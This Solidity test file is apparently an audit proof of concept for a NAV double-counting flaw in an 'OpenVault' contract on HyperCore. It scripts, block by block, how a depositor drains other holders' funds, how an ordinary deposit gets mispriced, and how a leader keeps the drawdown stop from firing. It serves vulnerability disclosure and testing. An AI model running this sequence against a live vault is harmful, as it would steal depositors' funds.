// SPDX-License-Identifier: BUSL-1.1
pragma solidity 0.8.28;

import {OpenVault} from "../../src/OpenVault.sol";
import {TradingMode, VaultParams} from "../../src/types/VaultTypes.sol";
import {VaultTestBase} from "../utils/VaultTestBase.sol";

/// @notice PoC for C-1: a deposit that has already landed on HyperCore is counted "in flight" again once the vault
///         itself moves USDC from HyperCore to HyperEVM, so the NAV counts that deposit twice.
///
///         Where (commit 066aded):
///         - contracts/src/OpenVaultBase.sol:363-370 `_inFlight`: for CORE_CREDIT_BLOCKS (10) blocks after a transfer
///           to HyperCore, the transfer counts as in flight whenever the HyperCore value is below
///           `pendingCoreBase + pendingToCore / 2`. The check is stateless: nothing records that the deposit was
///           already seen landing.
///         - contracts/src/OpenVaultBase.sol:356-359 `_netAssets` = cash + in flight - owed + HyperCore value.
///         - contracts/src/OpenVaultBase.sol:467-483 `_deployIdle` sets `pendingToCore`, `pendingCoreBase` and
///           `pendingToCoreBlock`.
///         - contracts/src/OpenVaultQueue.sol:377-390 `_requestFunds` and contracts/src/OpenVaultOps.sol:45-55
///           `withdrawFromCore` send USDC from HyperCore to HyperEVM (`_bridgeUsdcToEvm`,
///           contracts/src/OpenVaultBase.sol:397-403). That lowers the HyperCore value below the threshold, and the
///           landed deposit is added to the NAV a second time.
///         - contracts/src/OpenVaultBase.sol:381 (`_sync`) and contracts/src/OpenVaultOps.sol:229-232
///           (`_drawdownConfirmed`): any price read above the drawdown limit clears `drawdownSeenAt`.
///
///         HyperCore behaviour used (the simulator follows all of it, no shortcut added here): a deposit credit lands
///         after its HyperEVM block, a HyperCore -> HyperEVM transfer arrives in the next HyperEVM block, and
///         precompiles show the state at the start of the block.
contract C1InFlightDoubleCountTest is VaultTestBase {
    address internal mallory = makeAddr("mallory");
    address internal carol = makeAddr("carol");

    /// @dev The site's create-form defaults (test/FormDefaults.t.sol): no lock-up, no buffer, no minimum leader
    ///      share, drawdown stop off.
    function _formParams(TradingMode mode) internal pure returns (VaultParams memory params) {
        params = _params(mode);
        params.performanceFeeBps = 2000;
        params.entryFeeBps = 0;
        params.closeFeeBps = 0;
        params.closeSlippageBps = 100;
        params.minLeaderShareBps = 0;
        params.maxDrawdownBps = 10_000;
        params.priceBandBps = 100;
        params.maxOrderNotionalBps = 5000;
        params.lockupSeconds = 0;
        params.liquidityBufferBps = 0;
        if (mode == TradingMode.Agent) params.markets = new uint32[](0);
    }

    function _user(OpenVault vault, address who, uint256 amount) internal {
        _fund(who, amount);
        _approveVault(vault, who);
    }

    function _none() internal pure returns (uint32[] memory) {
        return new uint32[](0);
    }

    /// @dev What the vault really holds: USDC on HyperEVM not owed to withdrawers plus the HyperCore account.
    function _trueNav(OpenVault vault) internal returns (uint256) {
        uint256 cash = usdc.balanceOf(address(vault));
        uint256 owed = vault.totalOwed();
        uint256 core =
            hyperCore.readPerpBalance(address(vault), 0) + hyperCore.readSpotBalance(address(vault), 0).total / 100;
        return cash + core - owed;
    }

    /// @dev Shares `who` must burn now to be owed `want` USDC (grossed up for the performance fee).
    function _sharesFor(OpenVault vault, address who, uint256 want) internal view returns (uint256) {
        uint256 price = vault.sharePrice();
        uint256 entry = vault.entryPrice(who);
        uint256 feeE18 = price > entry ? (price - entry) * vault.performanceFeeBps() * 1e18 / (price * 10_000) : 0;
        return (want * 1e30 / price) * 1e18 / (1e18 - feeE18) + 1;
    }

    /// @dev Anyone sights the drawdown (one `triggerEmergency` call).
    function _sight(OpenVault vault) internal {
        vm.prank(keeper);
        vault.triggerEmergency(0, _none(), _none(), new uint64[](0));
    }

    /// Outsider drain on a default (no lock-up) strict vault, four blocks:
    /// 1. Leader seed 1,000 + Alice 10,000: the other holders own 10,999.
    /// 2. Block N: Mallory deposits 100,000 (pendingToCore = 100,000).
    /// 3. Block N+1: the credit has landed, the NAV is right (110,999). Mallory withdraws 60% of her shares at the
    ///    fair price; the queue asks HyperCore for 60,000.
    /// 4. Block N+2: HyperCore holds 50,999, below base + 50,000, so the 100,000 counts again: NAV 150,999.
    ///    Mallory withdraws, at that price, what HyperCore still holds.
    /// 5. Block N+3: any `processWithdrawal` pays her. Expected: Mallory gains 10,993.99 of the other holders'
    ///    10,999, 5.00 is left in the vault, and once the window ends Alice's 10,000 is worth 1.48.
    function test_depositRecountedAfterOwnWithdrawal_outsiderDrainsVault() public {
        OpenVault vault = _createVault(_formParams(TradingMode.Strict));
        _deposit(vault, alice, 10_000e6);
        uint256 victims = _trueNav(vault);
        assertApproxEqAbs(victims, 10_999e6, 1e6);

        uint256 stake = 100_000e6;
        _user(vault, mallory, stake);
        uint256 before = usdc.balanceOf(mallory);

        // Block N: deposit.
        vm.prank(mallory);
        uint256 shares = vault.deposit(stake, type(uint256).max);
        _nextBlocks(1);

        // Block N+1: fair NAV; withdraw 60% of the shares.
        assertApproxEqAbs(uint256(vault.netAssets()), victims + stake, 1e6, "fair NAV after the credit lands");
        vm.prank(mallory);
        uint256 first = vault.withdraw(shares * 60 / 100, 0, _none());
        _nextBlocks(1);

        // Block N+2: the landed deposit is counted twice.
        uint256 real = _trueNav(vault);
        uint256 shown = uint256(vault.netAssets());
        emit log_named_decimal_uint("real NAV  ", real, 6);
        emit log_named_decimal_uint("vault NAV ", shown, 6);
        assertApproxEqAbs(real, victims + stake * 40 / 100, 1e6);
        assertApproxEqAbs(shown, real + stake, 1e6, "the deposit is counted twice");

        // Withdraw, at the inflated price, what HyperCore still holds.
        uint256 burn = _sharesFor(vault, mallory, real - 5e6);
        vm.prank(mallory);
        uint256 second = vault.withdraw(burn, 0, _none());
        assertTrue(_paid(vault, first), "the first withdrawal is paid in the same call");
        _nextBlocks(1);

        // Block N+3: anyone pays the second withdrawal.
        vm.prank(keeper);
        vault.processWithdrawal(second, _none());
        assertTrue(_paid(vault, second), "the second withdrawal is paid in full");

        uint256 profit = usdc.balanceOf(mallory) - before;
        emit log_named_decimal_uint("mallory's profit       ", profit, 6);
        emit log_named_decimal_uint("other holders' money   ", victims, 6);
        emit log_named_decimal_uint("left in the vault      ", _trueNav(vault), 6);
        assertGt(profit, victims * 99 / 100, "mallory takes the other holders' money");
        assertLt(_trueNav(vault), 10e6, "almost nothing is left");

        _nextBlocks(vault.CORE_CREDIT_BLOCKS());
        uint256 aliceWorth = vault.balanceOf(alice) * vault.sharePrice() / 1e30;
        emit log_named_decimal_uint("alice's 10,000 is now  ", aliceWorth, 6);
        assertLt(aliceWorth, 10e6);
    }

    /// The same double count without any timing assumption: a withdrawal and a larger deposit in ONE block.
    /// The deposit's baseline (`pendingCoreBase`) is read while the withdrawal's USDC is still on HyperCore, and that
    /// USDC leaves after the block. Mallory holds 30,000; in one block she withdraws all of it and deposits 60,000.
    /// Expected: real NAV 70,999, vault NAV 100,999 (30,000 counted twice); share price 1.4225 against a fair 1.0.
    function test_withdrawalThenLargerDepositInOneBlock_sameDoubleCount() public {
        OpenVault vault = _createVault(_formParams(TradingMode.Strict));
        _deposit(vault, alice, 10_000e6);
        _user(vault, mallory, 90_000e6);
        vm.prank(mallory);
        uint256 shares = vault.deposit(30_000e6, type(uint256).max);
        _nextBlocks(vault.CORE_CREDIT_BLOCKS() + 1);
        uint256 fair = vault.sharePrice();

        vm.startPrank(mallory);
        vault.withdraw(shares, 0, _none());
        vault.deposit(60_000e6, type(uint256).max);
        vm.stopPrank();
        _nextBlocks(1);

        uint256 real = _trueNav(vault);
        uint256 shown = uint256(vault.netAssets());
        emit log_named_decimal_uint("real NAV   ", real, 6);
        emit log_named_decimal_uint("vault NAV  ", shown, 6);
        emit log_named_decimal_uint("fair price ", fair, 18);
        emit log_named_decimal_uint("shown price", vault.sharePrice(), 18);
        assertApproxEqAbs(shown, real + 30_000e6, 1e6, "30,000 of the deposit is counted twice");
        assertGt(vault.sharePrice(), fair * 140 / 100);
    }

    /// No attacker: an ordinary withdrawal two blocks after an ordinary deposit misprices the vault for whoever
    /// deposits next. Alice 10,000, Bob deposits 10,000 (block N), Alice withdraws 60% (block N+2). In block N+4 the
    /// price shows 1.6667 against a fair 1.0; Carol deposits 10,000 then and, once the window ends, her shares are
    /// worth 7,142.78 (a 29% loss).
    function test_ordinaryDepositThenWithdrawal_nextDepositorOverpays() public {
        OpenVault vault = _createVault(_formParams(TradingMode.Agent));
        _user(vault, carol, 10_000e6);
        uint256 aliceShares = _deposit(vault, alice, 10_000e6);

        vm.prank(bob);
        vault.deposit(10_000e6, type(uint256).max); // block N
        _nextBlocks(2);
        uint256 fair = vault.sharePrice();
        vm.prank(alice);
        vault.withdraw(aliceShares * 60 / 100, 0, _none()); // block N+2: 6,000 leaves HyperCore
        _nextBlocks(2);

        uint256 shown = vault.sharePrice(); // block N+4
        emit log_named_decimal_uint("fair price ", fair, 18);
        emit log_named_decimal_uint("shown price", shown, 18);
        assertGt(shown, fair * 160 / 100, "Bob's landed deposit counts again");

        vm.prank(carol);
        uint256 carolShares = vault.deposit(10_000e6, type(uint256).max);
        _nextBlocks(vault.CORE_CREDIT_BLOCKS());
        uint256 carolWorth = carolShares * vault.sharePrice() / 1e30;
        emit log_named_decimal_uint("carol's 10,000 is now", carolWorth, 6);
        assertLt(carolWorth, 8_000e6, "carol lost over a fifth of her deposit to the other holders");
    }

    /// Drawdown stop: a strict leader double-counts the vault's own USDC so the stop never confirms.
    /// The stop needs the price seen below the limit for PRICE_CONFIRM_DELAY (10 minutes); any read above the limit
    /// in between clears `drawdownSeenAt`. The leader, with no deposit from anyone:
    ///   withdrawFromCore(4,000) -> deployToCore() -> withdrawFromCore(half of pendingToCore + 1) -> checkpoint().
    /// For the rest of the ten blocks the redeployed USDC counts twice and the price reads above the limit.
    /// Setup: default test params (20% limit), Alice 10,000, then a 40% loss (true price about 0.60).
    /// Control: sightings every 2.5 minutes stop the vault at the tenth minute.
    /// With the leader's four calls once every ten minutes: the price shows 0.9637 (limit 0.80), `drawdownSeenAt`
    /// is cleared, and after a full hour of sightings every 2.5 minutes the vault is still not stopped.
    function test_leaderRecountsVaultUsdc_drawdownStopNeverConfirms() public {
        OpenVault vault = _createVault(TradingMode.Strict); // maxDrawdownBps = 2000
        _deposit(vault, alice, 10_000e6);
        uint64 perp = hyperCore.readPerpBalance(address(vault), 0);

        _setPerpBalance(vault, perp * 60 / 100); // a 40% loss, twice the limit
        uint256 truePrice = vault.sharePrice();
        assertLt(truePrice, 0.61e18);
        uint256 step = vault.PRICE_CONFIRM_DELAY() / 4;

        // Control: the stop fires after ten minutes of sightings.
        uint256 snap = vm.snapshotState();
        _sight(vault);
        for (uint256 i = 0; i < 4; i++) {
            vm.warp(block.timestamp + step);
            _sight(vault);
        }
        assertTrue(vault.emergency(), "control: the drawdown stop fires after 10 minutes");
        vm.revertToState(snap);

        // The same sightings for an hour, with the leader's four calls once every ten minutes.
        uint256 start = block.timestamp;
        _sight(vault);
        for (uint256 round = 0; round < 6; round++) {
            for (uint256 i = 0; i < 3; i++) {
                vm.warp(block.timestamp + step);
                _sight(vault);
                assertFalse(vault.emergency());
            }
            uint256 nextSighting = block.timestamp + step;
            _recountVaultUsdc(vault);
            if (round == 0) {
                emit log_named_decimal_uint("true price            ", truePrice, 18);
                emit log_named_decimal_uint("price the vault shows ", vault.sharePrice(), 18);
                assertGt(vault.sharePrice(), 0.8e18, "above the 20% limit while the USDC counts twice");
            }
            assertEq(vault.drawdownSeenAt(), 0, "the confirmation is cleared");

            // The double count ends by itself; the price is 0.60 again and the confirmation restarts from zero.
            _nextBlocks(vault.CORE_CREDIT_BLOCKS());
            assertApproxEqRel(vault.sharePrice(), truePrice, 0.001e18);
            vm.warp(nextSighting);
            _sight(vault);
            assertFalse(vault.emergency(), "ten minutes of sightings, and no stop");
            assertEq(vault.drawdownSeenAt(), block.timestamp, "the ten minutes start again");
        }
        assertGe(block.timestamp - start, 1 hours);
        assertFalse(vault.emergency(), "an hour at twice the limit, seen every 2.5 minutes: the vault still runs");
        assertApproxEqRel(vault.sharePrice(), truePrice, 0.001e18, "the moves themselves gained or lost nothing");
    }

    /// @dev The leader's four calls, one per block; only the vault's own USDC moves.
    function _recountVaultUsdc(OpenVault vault) internal {
        vm.prank(leader);
        vault.withdrawFromCore(4_000e6); // free margin to HyperEVM
        _nextBlocks(1);
        vm.prank(leader);
        vault.deployToCore(); // back to HyperCore: pendingToCore = all idle USDC
        _nextBlocks(1);
        uint64 half = uint64(vault.pendingToCore() / 2 + 1e6);
        vm.prank(leader);
        vault.withdrawFromCore(half); // HyperCore value now below base + half: the landed USDC counts again
        _nextBlocks(1);
        vm.prank(leader);
        vault.checkpoint(); // a price read above the limit clears the drawdown
    }
}
